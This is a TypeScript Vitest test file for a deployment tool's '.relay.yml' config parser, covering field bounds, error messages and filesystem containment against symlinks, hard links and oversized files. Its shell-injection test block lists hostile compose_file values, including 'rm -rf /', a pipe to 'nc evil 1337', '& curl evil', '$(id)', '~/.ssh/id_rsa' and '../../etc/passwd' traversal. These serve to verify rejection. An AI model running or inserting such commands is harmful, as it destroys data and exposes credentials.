import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { execFileSync } from "node:child_process";
import { link, mkdtemp, mkdir, writeFile, rm, symlink } from "node:fs/promises";
import { tmpdir } from "node:os";
import { resolve } from "node:path";
import {
  parseRelayConfig,
  loadRelayConfig,
  assertComposeFileContained,
  RelayConfigError,
  RELAY_CONFIG_MAX_BYTES,
} from "./relay.js";

describe("parseRelayConfig", () => {
  it("parses minimal valid config", () => {
    const config = parseRelayConfig(`
name: my-app
health: /api/health
`);
    expect(config.name).toBe("my-app");
    expect(config.health).toBe("/api/health");
    expect(config.compose_file).toBe("docker-compose.yml");
    expect(config.command).toBeUndefined();
    expect(config.pre_update).toEqual([]);
    expect(config.post_update).toEqual([]);
    expect(config.rollback).toBe(true);
  });

  it("parses full config with all fields", () => {
    const config = parseRelayConfig(`
name: production-api
health: /health
compose_file: docker-compose.prod.yml
command: make deploy
pre_update:
  - make db-generate
  - npm run build
post_update:
  - docker compose exec backend npx prisma migrate deploy
rollback: false
`);
    expect(config.name).toBe("production-api");
    expect(config.health).toBe("/health");
    expect(config.compose_file).toBe("docker-compose.prod.yml");
    expect(config.command).toBe("make deploy");
    expect(config.pre_update).toEqual(["make db-generate", "npm run build"]);
    expect(config.post_update).toEqual([
      "docker compose exec backend npx prisma migrate deploy",
    ]);
    expect(config.rollback).toBe(false);
  });

  it("applies default values", () => {
    const config = parseRelayConfig(`
name: app
health: /up
`);
    expect(config.compose_file).toBe("docker-compose.yml");
    expect(config.rollback).toBe(true);
    expect(config.pre_update).toEqual([]);
    expect(config.post_update).toEqual([]);
  });

  it("rejects missing name", () => {
    expect(() =>
      parseRelayConfig(`
health: /api/health
`),
    ).toThrow(RelayConfigError);
  });

  it("rejects missing health", () => {
    expect(() =>
      parseRelayConfig(`
name: my-app
`),
    ).toThrow(RelayConfigError);
  });

  it("rejects empty name", () => {
    expect(() =>
      parseRelayConfig(`
name: ""
health: /health
`),
    ).toThrow(RelayConfigError);
  });

  it("rejects non-object YAML", () => {
    expect(() => parseRelayConfig("just a string")).toThrow(RelayConfigError);
  });

  it("rejects empty YAML", () => {
    expect(() => parseRelayConfig("")).toThrow(RelayConfigError);
  });

  it("provides clear error messages", () => {
    try {
      parseRelayConfig(`
health: /health
`);
      expect.unreachable("should have thrown");
    } catch (err) {
      expect(err).toBeInstanceOf(RelayConfigError);
      expect((err as RelayConfigError).message).toContain("name");
    }
  });

  it("supports custom command mode", () => {
    const config = parseRelayConfig(`
name: custom-deploy
health: /health
command: ./deploy.sh --production
`);
    expect(config.command).toBe("./deploy.sh --production");
  });

  describe("step_timeout_seconds", () => {
    it("is undefined when absent", () => {
      const config = parseRelayConfig(`
name: app
health: /health
`);
      expect(config.step_timeout_seconds).toBeUndefined();
    });

    it("accepts a valid integer value", () => {
      const config = parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 600
`);
      expect(config.step_timeout_seconds).toBe(600);
    });

    it("rejects 0", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 0
`),
      ).toThrow(/step_timeout_seconds/);
    });

    it("rejects a negative value", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: -5
`),
      ).toThrow(/step_timeout_seconds/);
    });

    it("rejects a float value", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 1.5
`),
      ).toThrow(/step_timeout_seconds/);
    });

    it("rejects a string value", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: "600"
`),
      ).toThrow(/step_timeout_seconds/);
    });

    it("rejects an infinite value with the custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: .inf
`),
      ).toThrow("step_timeout_seconds must be a number");
    });

    it("accepts the lower boundary value 1", () => {
      const config = parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 1
`);
      expect(config.step_timeout_seconds).toBe(1);
    });

    it("accepts the upper boundary value 7200", () => {
      const config = parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 7200
`);
      expect(config.step_timeout_seconds).toBe(7200);
    });

    it("rejects 7201, one past the upper boundary", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 7201
`),
      ).toThrow(/step_timeout_seconds/);
    });

    // Exact user-facing texts (printed verbatim by RelayConfigError). The
    // zod 4 `error` parameter replaces v3's `invalid_type_error` and must
    // keep producing the SAME text for wrong-type values only.
    it("string value produces the identical custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: "600"
`),
      ).toThrow(
        "step_timeout_seconds: step_timeout_seconds must be a number",
      );
    });

    it("null value produces the identical custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: null
`),
      ).toThrow(
        "step_timeout_seconds: step_timeout_seconds must be a number",
      );
    });

    it("float value keeps the identical custom integer text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 1.5
`),
      ).toThrow("step_timeout_seconds must be an integer");
    });

    it("zero keeps the identical custom min text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 0
`),
      ).toThrow("step_timeout_seconds must be at least 1");
    });

    it("7201 keeps the identical custom max text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
step_timeout_seconds: 7201
`),
      ).toThrow("step_timeout_seconds must be at most 7200");
    });
  });

  // Same shape and message style as step_timeout_seconds. Bounds: retries
  // 1-30, interval 1-60 s; the engine defaults (5 attempts, 5 s) apply when
  // the field is absent (engine.test.ts and engine.health-delay.test.ts
  // pin the defaults; here it must simply parse as undefined).
  describe("health_retries", () => {
    it("is undefined when absent", () => {
      const config = parseRelayConfig(`
name: app
health: /health
`);
      expect(config.health_retries).toBeUndefined();
    });

    it("accepts a valid integer value", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_retries: 20
`);
      expect(config.health_retries).toBe(20);
    });

    it("accepts the lower boundary value 1", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_retries: 1
`);
      expect(config.health_retries).toBe(1);
    });

    it("accepts the upper boundary value 30", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_retries: 30
`);
      expect(config.health_retries).toBe(30);
    });

    it("rejects 0 with the custom min text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_retries: 0
`),
      ).toThrow("health_retries must be at least 1");
    });

    it("rejects a negative value", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_retries: -1
`),
      ).toThrow(/health_retries/);
    });

    it("rejects 31, one past the upper boundary, with the custom max text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_retries: 31
`),
      ).toThrow("health_retries must be at most 30");
    });

    it("rejects a float value with the custom integer text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_retries: 1.5
`),
      ).toThrow("health_retries must be an integer");
    });

    it("rejects a string value with the custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_retries: "5"
`),
      ).toThrow("health_retries: health_retries must be a number");
    });

    it("rejects an infinite value with the custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_retries: .inf
`),
      ).toThrow("health_retries must be a number");
    });
  });

  describe("health_interval_seconds", () => {
    it("is undefined when absent", () => {
      const config = parseRelayConfig(`
name: app
health: /health
`);
      expect(config.health_interval_seconds).toBeUndefined();
    });

    it("accepts a valid integer value", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_interval_seconds: 30
`);
      expect(config.health_interval_seconds).toBe(30);
    });

    it("accepts the lower boundary value 1", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_interval_seconds: 1
`);
      expect(config.health_interval_seconds).toBe(1);
    });

    it("accepts the upper boundary value 60", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_interval_seconds: 60
`);
      expect(config.health_interval_seconds).toBe(60);
    });

    it("rejects 0 with the custom min text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_interval_seconds: 0
`),
      ).toThrow("health_interval_seconds must be at least 1");
    });

    it("rejects a negative value", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_interval_seconds: -1
`),
      ).toThrow(/health_interval_seconds/);
    });

    it("rejects 61, one past the upper boundary, with the custom max text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_interval_seconds: 61
`),
      ).toThrow("health_interval_seconds must be at most 60");
    });

    it("rejects a float value with the custom integer text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_interval_seconds: 1.5
`),
      ).toThrow("health_interval_seconds must be an integer");
    });

    it("rejects a string value with the custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_interval_seconds: "5"
`),
      ).toThrow("health_interval_seconds: health_interval_seconds must be a number");
    });

    it("rejects an infinite value with the custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_interval_seconds: .inf
`),
      ).toThrow("health_interval_seconds must be a number");
    });
  });

  // Same shape and message style as health_retries. The field names one
  // container-internal TCP port, so the bounds are a TCP port's own (1-65535)
  // and a fraction is not a port at all. An absent field stays undefined,
  // which is what makes src/deploy/engine.ts try its default port list
  // (3000, 3001, 4000, 5000, 8000, 8080) instead of a single port.
  describe("health_port", () => {
    it("is undefined when absent", () => {
      const config = parseRelayConfig(`
name: app
health: /health
`);
      expect(config.health_port).toBeUndefined();
    });

    it("accepts a valid port", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_port: 8080
`);
      expect(config.health_port).toBe(8080);
    });

    it("accepts the lower boundary value 1", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_port: 1
`);
      expect(config.health_port).toBe(1);
    });

    it("accepts the upper boundary value 65535", () => {
      const config = parseRelayConfig(`
name: app
health: /health
health_port: 65535
`);
      expect(config.health_port).toBe(65535);
    });

    // 0 used to parse and reach the health check as a falsy value, where
    // src/deploy/engine.ts read it as "no port configured" and used the
    // default list. A port 0 is not a port a container listens on.
    it("rejects 0 with the custom min text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_port: 0
`),
      ).toThrow("health_port must be at least 1");
    });

    it("rejects a negative value", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_port: -1
`),
      ).toThrow(/health_port/);
    });

    it("rejects 65536, one past the upper boundary, with the custom max text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_port: 65536
`),
      ).toThrow("health_port must be at most 65535");
    });

    it("rejects a fraction with the custom integer text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_port: 0.5
`),
      ).toThrow("health_port must be an integer");
    });

    // An infinite health_port stays pinned by "rejects an infinite health_port"
    // below; a non-number is pinned by "health_port wrong type ..." in the
    // issue-texts block.
  });

  // Both fields together parse independently (each keeps its own value).
  it("parses health_retries and health_interval_seconds together", () => {
    const config = parseRelayConfig(`
name: app
health: /health
health_retries: 12
health_interval_seconds: 10
`);
    expect(config.health_retries).toBe(12);
    expect(config.health_interval_seconds).toBe(10);
    // Absent step_timeout_seconds is untouched by the new fields.
    expect(config.step_timeout_seconds).toBeUndefined();
  });

  describe("issue texts reaching RelayConfigError (zod 4 migration pins)", () => {
    it("missing name uses the v4 default wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
health: /health
`),
      ).toThrow("name: Invalid input: expected string, received undefined");
    });

    it("empty name keeps the identical custom message", () => {
      expect(() =>
        parseRelayConfig(`
name: ""
health: /health
`),
      ).toThrow("name: name is required");
    });

    it("empty health keeps the identical custom message", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: ""
`),
      ).toThrow("health: health endpoint is required");
    });

    // A health without the leading "/" is appended to http://localhost:<port>
    // as is: "api/health" makes an invalid URL and "@x/" points at another
    // host, so the in-container probe fetch fails on every attempt and the
    // deploy fails at the health check with no hint that the config is the
    // cause.
    for (const value of ["api/health", "@x/"]) {
      it(`health without a leading slash is rejected: ${JSON.stringify(value)}`, () => {
        expect(() =>
          parseRelayConfig(`
name: app
health: ${JSON.stringify(value)}
`),
        ).toThrow("health: health must be a path starting with '/'");
      });
    }

    it("accepts a health path that is not the conventional /health", () => {
      const config = parseRelayConfig(`
name: app
health: /up
`);
      expect(config.health).toBe("/up");
    });

    it("health_port wrong type uses the custom wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
health_port: "x"
`),
      ).toThrow("health_port: health_port must be a number");
    });

    it("compose_file charset violation keeps the identical custom message", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
compose_file: "bad name"
`),
      ).toThrow(
        "compose_file must only contain letters, digits, '.', '_', '/', or '-'",
      );
    });

    it("absolute compose_file keeps the identical custom refine message", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
compose_file: "/etc/passwd"
`),
      ).toThrow(
        "compose_file must be a path relative to the app directory, not absolute",
      );
    });

    it("compose_file wrong type uses the default wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
compose_file: 5
`),
      ).toThrow("compose_file: Invalid input: expected string, received number");
    });

    it("pre_update wrong type uses the default wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
pre_update: "not-a-list"
`),
      ).toThrow("pre_update: Invalid input: expected array, received string");
    });

    it("pre_update item wrong type uses the default wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
pre_update:
  - 5
`),
      ).toThrow("pre_update.0: Invalid input: expected string, received number");
    });

    it("rollback wrong type uses the default wrong-type text", () => {
      expect(() =>
        parseRelayConfig(`
name: app
health: /health
rollback: "yes"
`),
      ).toThrow("rollback: Invalid input: expected boolean, received string");
    });
  });

  describe("compose_file shell-injection hardening", () => {
    const validValues = [
      "docker-compose.yml",
      "docker-compose.prod.yml",
      "deploy/compose.yml",
      "compose.yaml",
      "infra/docker/compose.prod.yml",
      "a_b-c.0.1.yml",
    ];

    for (const value of validValues) {
      it(`accepts safe value: ${value}`, () => {
        const config = parseRelayConfig(`
name: app
health: /health
compose_file: ${value}
`);
        expect(config.compose_file).toBe(value);
      });
    }

    // Each entry exercises a distinct shell-injection or path-traversal
    // vector that the hardening must reject before the value reaches the
    // shell layer.
    const malicious: [string, string][] = [
      ["single quote", "docker-compose.yml'; rm -rf /#"],
      ["double quote", 'docker-compose.yml"; echo pwned'],
      ["semicolon", "docker-compose.yml; touch /tmp/x"],
      ["pipe", "docker-compose.yml | nc evil 1337"],
      ["backtick command sub", "docker-compose.yml`whoami`"],
      ["dollar command sub", "docker-compose.yml$(id)"],
      ["space", "docker-compose.yml extra"],
      ["newline", "docker-compose.yml\nrm -rf /"],
      ["null byte", "docker-compose.yml\u0000.evil"],
      // `..` segments moved to loadRelayConfig's FS-aware containment
      // check — see the `assertComposeFileContained` describe block.
      // parseRelayConfig now accepts them at the string level; tests
      // below confirm that tolerance explicitly.
      ["ampersand", "docker-compose.yml & curl evil"],
      ["redirect", "docker-compose.yml > /tmp/x"],
      ["glob", "docker-compose.y*"],
      ["tilde", "~/.ssh/id_rsa"],
      ["absolute path", "/etc/passwd"],
      ["absolute compose path", "/var/lib/docker/compose.yml"],
      ["backslash", "deploy\\compose.yml"],
      ["leading whitespace", " docker-compose.yml"],
      ["trailing whitespace", "docker-compose.yml "],
      ["control char SOH", "docker-compose.yml\u0001evil"],
      ["empty string", ""],
    ];

    for (const [label, value] of malicious) {
      it(`rejects ${label}: ${JSON.stringify(value)}`, () => {
        // YAML-quoted so newlines / nulls / specials survive the load.
        const yaml = `name: app\nhealth: /health\ncompose_file: ${JSON.stringify(value)}\n`;
        expect(() => parseRelayConfig(yaml)).toThrow(RelayConfigError);
      });
    }

    it("error message points at compose_file", () => {
      try {
        parseRelayConfig(`
name: app
health: /health
compose_file: "evil; rm -rf /"
`);
        expect.unreachable("should have thrown");
      } catch (err) {
        expect(err).toBeInstanceOf(RelayConfigError);
        expect((err as RelayConfigError).message).toContain("compose_file");
      }
    });

    // These `..`-bearing shapes pass parse-time validation now (the
    // lexical ban moved to loadRelayConfig) but must still be rejected
    // once they hit the filesystem layer. Assertion lives below in the
    // `assertComposeFileContained` + `loadRelayConfig` describes; here
    // we just confirm parseRelayConfig is now tolerant of the SYNTAX.
    for (const value of [
      "../other-app/docker-compose.yml",
      "deploy/../compose.yml",
      "../../etc/passwd",
    ]) {
      it(`accepts \`..\` syntax at parse time (containment enforced at load time): ${value}`, () => {
        const yaml = `name: app\nhealth: /health\ncompose_file: ${JSON.stringify(value)}\n`;
        expect(() => parseRelayConfig(yaml)).not.toThrow();
      });
    }
  });
});

describe("assertComposeFileContained", () => {
  // Simulate the production layout: APPS_DIR is a parent, appDir is a
  // child of that parent. Use POSIX-shaped paths — the runtime target
  // is always Linux; cross-platform Windows tests aren't relevant.
  const APPS_DIR = "/apps";
  const appDir = "/apps/my-app";

  // These cases use abstract /apps paths that do not exist on disk, so the
  // realpath (symlink) pass short-circuits on ENOENT and only the lexical
  // check runs. The on-disk symlink behaviour is covered by the
  // "symlink containment" describe below.
  it("accepts a compose file inside the app directory", async () => {
    await expect(
      assertComposeFileContained(appDir, "docker-compose.yml"),
    ).resolves.toBeUndefined();
  });

  it("accepts a compose file in a nested directory of the app", async () => {
    await expect(
      assertComposeFileContained(appDir, "deploy/compose.yml"),
    ).resolves.toBeUndefined();
  });

  it("accepts a compose file in a sibling app directory", async () => {
    // The motivating case — agent-planforge at
    // /apps/agent-planforge/.relay.yml points at project-forge's
    // compose at /apps/project-forge/docker-compose.yml.
    await expect(
      assertComposeFileContained(appDir, "../other-app/docker-compose.yml"),
    ).resolves.toBeUndefined();
  });

  it("rejects a compose file that escapes the apps root", async () => {
    await expect(
      assertComposeFileContained(appDir, "../../etc/passwd"),
    ).rejects.toThrow(/resolves outside the apps directory/);
  });

  it("rejects a compose file that escapes via an embedded `..` segment", async () => {
    // `/apps/my-app/deploy/../../../etc/passwd` → `/etc/passwd`.
    await expect(
      assertComposeFileContained(appDir, "deploy/../../../etc/passwd"),
    ).rejects.toThrow(/resolves outside the apps directory/);
  });

  it("rejects a sibling-prefix false-positive (apps vs appsteak)", async () => {
    // Without the trailing `sep` in the startsWith check, a sibling
    // directory sharing APPS_DIR's name prefix (e.g. /appsteak/...) would
    // pass containment — this test pins the tightened check.
    await expect(
      assertComposeFileContained(
        "/appsteak/my-app",
        "../../apps/my-app/compose.yml",
      ),
    ).rejects.toThrow(/resolves outside the apps directory/);
  });

  it("error message names both the resolved path and the apps directory", async () => {
    try {
      await assertComposeFileContained(appDir, "../../etc/passwd");
      expect.unreachable();
    } catch (err) {
      expect(err).toBeInstanceOf(RelayConfigError);
      const msg = (err as RelayConfigError).message;
      expect(msg).toContain("/etc/passwd");
      expect(msg).toContain(APPS_DIR);
    }
  });
});

describe("assertComposeFileContained — symlink containment", () => {
  let tmpRoot: string;

  beforeEach(async () => {
    tmpRoot = await mkdtemp(resolve(tmpdir(), "agent-relay-compose-symlink-"));
  });

  afterEach(async () => {
    await rm(tmpRoot, { recursive: true, force: true });
  });

  it("rejects a compose_file that escapes APPS_DIR through a symlink", async () => {
    // Layout: <tmpRoot>/apps/my-app with a symlink my-app/link -> <tmpRoot>/escaped
    // (escaped is OUTSIDE the apps root). `link/docker-compose.yml` is lexically
    // contained (link looks like a subdir) but realpath resolves outside APPS_DIR.
    const appDir = resolve(tmpRoot, "apps", "my-app");
    const escaped = resolve(tmpRoot, "escaped");
    await mkdir(appDir, { recursive: true });
    await mkdir(escaped, { recursive: true });
    await writeFile(resolve(escaped, "docker-compose.yml"), "services: {}\n");
    await symlink(escaped, resolve(appDir, "link"));

    await expect(
      assertComposeFileContained(appDir, "link/docker-compose.yml"),
    ).rejects.toThrow(/symlink/);
  });

  it("accepts a real (non-symlinked) sibling app on disk", async () => {
    const appDir = resolve(tmpRoot, "apps", "my-app");
    const sibling = resolve(tmpRoot, "apps", "other-app");
    await mkdir(appDir, { recursive: true });
    await mkdir(sibling, { recursive: true });
    await writeFile(resolve(sibling, "docker-compose.yml"), "services: {}\n");

    await expect(
      assertComposeFileContained(appDir, "../other-app/docker-compose.yml"),
    ).resolves.toBeUndefined();
  });

  it("tolerates a not-yet-present compose file (ENOENT) without rejecting", async () => {
    const appDir = resolve(tmpRoot, "apps", "my-app");
    await mkdir(appDir, { recursive: true });

    await expect(
      assertComposeFileContained(appDir, "docker-compose.yml"),
    ).resolves.toBeUndefined();
  });
});

describe("loadRelayConfig — filesystem containment", () => {
  let tmpRoot: string;

  beforeEach(async () => {
    // Build a realistic APPS_DIR / appDir pair on disk so loadRelayConfig
    // can read a real file AND the containment check runs against real
    // resolved paths.
    tmpRoot = await mkdtemp(resolve(tmpdir(), "agent-relay-containment-"));
    await mkdir(resolve(tmpRoot, "sibling-app"), { recursive: true });
    await writeFile(
      resolve(tmpRoot, "sibling-app", "docker-compose.yml"),
      "services: {}\n",
    );
    await mkdir(resolve(tmpRoot, "my-app"), { recursive: true });
  });

  afterEach(async () => {
    await rm(tmpRoot, { recursive: true, force: true });
  });

  it("loads a config whose compose_file points at a sibling app", async () => {
    const appDir = resolve(tmpRoot, "my-app");
    await writeFile(
      resolve(appDir, ".relay.yml"),
      [
        "name: my-app",
        "health: /healthz",
        "compose_file: ../sibling-app/docker-compose.yml",
        "command: echo deploy",
      ].join("\n"),
    );
    const config = await loadRelayConfig(appDir);
    expect(config.compose_file).toBe("../sibling-app/docker-compose.yml");
  });

  it("rejects a config whose compose_file escapes the apps root", async () => {
    const appDir = resolve(tmpRoot, "my-app");
    await writeFile(
      resolve(appDir, ".relay.yml"),
      [
        "name: my-app",
        "health: /healthz",
        "compose_file: ../../outside/docker-compose.yml",
      ].join("\n"),
    );
    await expect(loadRelayConfig(appDir)).rejects.toThrow(
      /resolves outside the apps directory/,
    );
  });

  it("rejects an infinite health_port", () => {
    expect(() =>
      parseRelayConfig(`
name: app
health: /health
health_port: .inf
`),
    ).toThrow(/health_port/);
  });
});

describe("parseRelayConfig: YAML syntax errors", () => {
  it("wraps a YAMLException in RelayConfigError naming line and column, not the file text", () => {
    const content = "name: app\nhealth: /health\nsecretmarker: [unterminated\n";
    let thrown: unknown;
    try {
      parseRelayConfig(content);
    } catch (err) {
      thrown = err;
    }
    expect(thrown).toBeInstanceOf(RelayConfigError);
    const message = (thrown as RelayConfigError).message;
    expect(message).toMatch(/line \d+, column \d+/);
    expect(message).not.toContain("secretmarker");
    expect(message).not.toContain("unterminated");
  });

  it("reports a one-based position for a syntax error on the first line", () => {
    expect(() => parseRelayConfig("key: a: b\n")).toThrow("Invalid YAML in .relay.yml at line 1, column 7");
    expect(() => parseRelayConfig("name: app\nhealth: a: b\n")).toThrow("Invalid YAML in .relay.yml at line 2, column 10");
  });
});

describe("loadRelayConfig: bounded regular-file read", () => {
  let tmpRoot: string;
  let appDir: string;
  const VALID = "name: my-app\nhealth: /healthz\n";

  beforeEach(async () => {
    tmpRoot = await mkdtemp(resolve(tmpdir(), "agent-relay-bounded-config-"));
    appDir = resolve(tmpRoot, "my-app");
    await mkdir(appDir, { recursive: true });
  });

  afterEach(async () => {
    await rm(tmpRoot, { recursive: true, force: true });
  });

  it("loads a regular .relay.yml", async () => {
    await writeFile(resolve(appDir, ".relay.yml"), VALID);
    const config = await loadRelayConfig(appDir);
    expect(config.name).toBe("my-app");
  });

  it("refuses a symlinked .relay.yml without leaking the target", async () => {
    const target = resolve(tmpRoot, "host-secret.yml");
    await writeFile(target, "name: leaked-name\nhealth: /healthz\n");
    await symlink(target, resolve(appDir, ".relay.yml"));
    const err = await loadRelayConfig(appDir).then(
      () => undefined,
      (e: unknown) => e,
    );
    expect(err).toBeInstanceOf(RelayConfigError);
    const message = (err as RelayConfigError).message;
    expect(message).toMatch(/regular file/);
    expect(message).not.toContain("host-secret");
    expect(message).not.toContain("leaked-name");
  });

  it("refuses a dangling symlinked .relay.yml", async () => {
    await symlink(resolve(tmpRoot, "gone.yml"), resolve(appDir, ".relay.yml"));
    await expect(loadRelayConfig(appDir)).rejects.toThrow(/regular file/);
  });

  it("refuses a symlink to /dev/zero", async () => {
    await symlink("/dev/zero", resolve(appDir, ".relay.yml"));
    await expect(loadRelayConfig(appDir)).rejects.toThrow(RelayConfigError);
  });

  it(
    "refuses a FIFO .relay.yml without hanging",
    async () => {
      execFileSync("mkfifo", [resolve(appDir, ".relay.yml")]);
      await expect(loadRelayConfig(appDir)).rejects.toThrow(/regular file/);
    },
    3000,
  );

  it("refuses a directory named .relay.yml", async () => {
    await mkdir(resolve(appDir, ".relay.yml"));
    await expect(loadRelayConfig(appDir)).rejects.toThrow(/regular file/);
  });

  it("refuses a .relay.yml over the size cap", async () => {
    const comment = "#".repeat(RELAY_CONFIG_MAX_BYTES + 1 - VALID.length - 1) + "\n";
    await writeFile(resolve(appDir, ".relay.yml"), VALID + comment);
    await expect(loadRelayConfig(appDir)).rejects.toThrow(/larger than 256 KiB/);
  });

  it("accepts a .relay.yml of exactly the size cap", async () => {
    const comment = "#".repeat(RELAY_CONFIG_MAX_BYTES - VALID.length - 1) + "\n";
    const content = VALID + comment;
    expect(Buffer.byteLength(content)).toBe(RELAY_CONFIG_MAX_BYTES);
    await writeFile(resolve(appDir, ".relay.yml"), content);
    const config = await loadRelayConfig(appDir);
    expect(config.name).toBe("my-app");
  });

  it("still reports a missing .relay.yml as not found", async () => {
    await expect(loadRelayConfig(appDir)).rejects.toThrow(/No \.relay\.yml found/);
  });

  it("reports invalid YAML on disk with line and column but not the file text", async () => {
    await writeFile(resolve(appDir, ".relay.yml"), "name: app\nhealth: [secretmarker\n");
    const err = await loadRelayConfig(appDir).then(
      () => undefined,
      (e: unknown) => e,
    );
    expect(err).toBeInstanceOf(RelayConfigError);
    expect((err as RelayConfigError).message).toMatch(/line \d+, column \d+/);
    expect((err as RelayConfigError).message).not.toContain("secretmarker");
  });
});

// A hard link gives `.relay.yml` the content of another file on the same
// filesystem without being a symlink, so the working-tree loader refuses a
// `.relay.yml` that is not the only name of its file.
describe("loadRelayConfig: hard-linked .relay.yml", () => {
  let tmpRoot: string;
  let appDir: string;
  const VALID = "name: my-app\nhealth: /healthz\n";

  beforeEach(async () => {
    tmpRoot = await mkdtemp(resolve(tmpdir(), "agent-relay-hardlink-config-"));
    appDir = resolve(tmpRoot, "my-app");
    await mkdir(appDir, { recursive: true });
  });

  afterEach(async () => {
    await rm(tmpRoot, { recursive: true, force: true });
  });

  it("refuses a .relay.yml that is a hard link to another file, without leaking it", async () => {
    const other = resolve(tmpRoot, "host-secret.yml");
    await writeFile(other, "name: leaked-name\nhealth: /healthz\n");
    await link(other, resolve(appDir, ".relay.yml"));

    const err = await loadRelayConfig(appDir).then(
      () => undefined,
      (e: unknown) => e,
    );
    expect(err).toBeInstanceOf(RelayConfigError);
    const message = (err as RelayConfigError).message;
    expect(message).toMatch(/more than one hard link/);
    expect(message).not.toContain("host-secret");
    expect(message).not.toContain("leaked-name");
  });

  it("refuses a valid .relay.yml as soon as it has a second name", async () => {
    await writeFile(resolve(appDir, ".relay.yml"), VALID);
    await link(resolve(appDir, ".relay.yml"), resolve(tmpRoot, "second-name.yml"));
    await expect(loadRelayConfig(appDir)).rejects.toThrow(/more than one hard link/);
  });

  it("loads a regular single-link .relay.yml", async () => {
    await writeFile(resolve(appDir, ".relay.yml"), VALID);
    const config = await loadRelayConfig(appDir);
    expect(config.name).toBe("my-app");
    expect(config.health).toBe("/healthz");
  });

  it("loads it again once the second name is removed", async () => {
    await writeFile(resolve(appDir, ".relay.yml"), VALID);
    const second = resolve(tmpRoot, "second-name.yml");
    await link(resolve(appDir, ".relay.yml"), second);
    await expect(loadRelayConfig(appDir)).rejects.toThrow(RelayConfigError);
    await rm(second);
    await expect(loadRelayConfig(appDir)).resolves.toMatchObject({ name: "my-app" });
  });
});
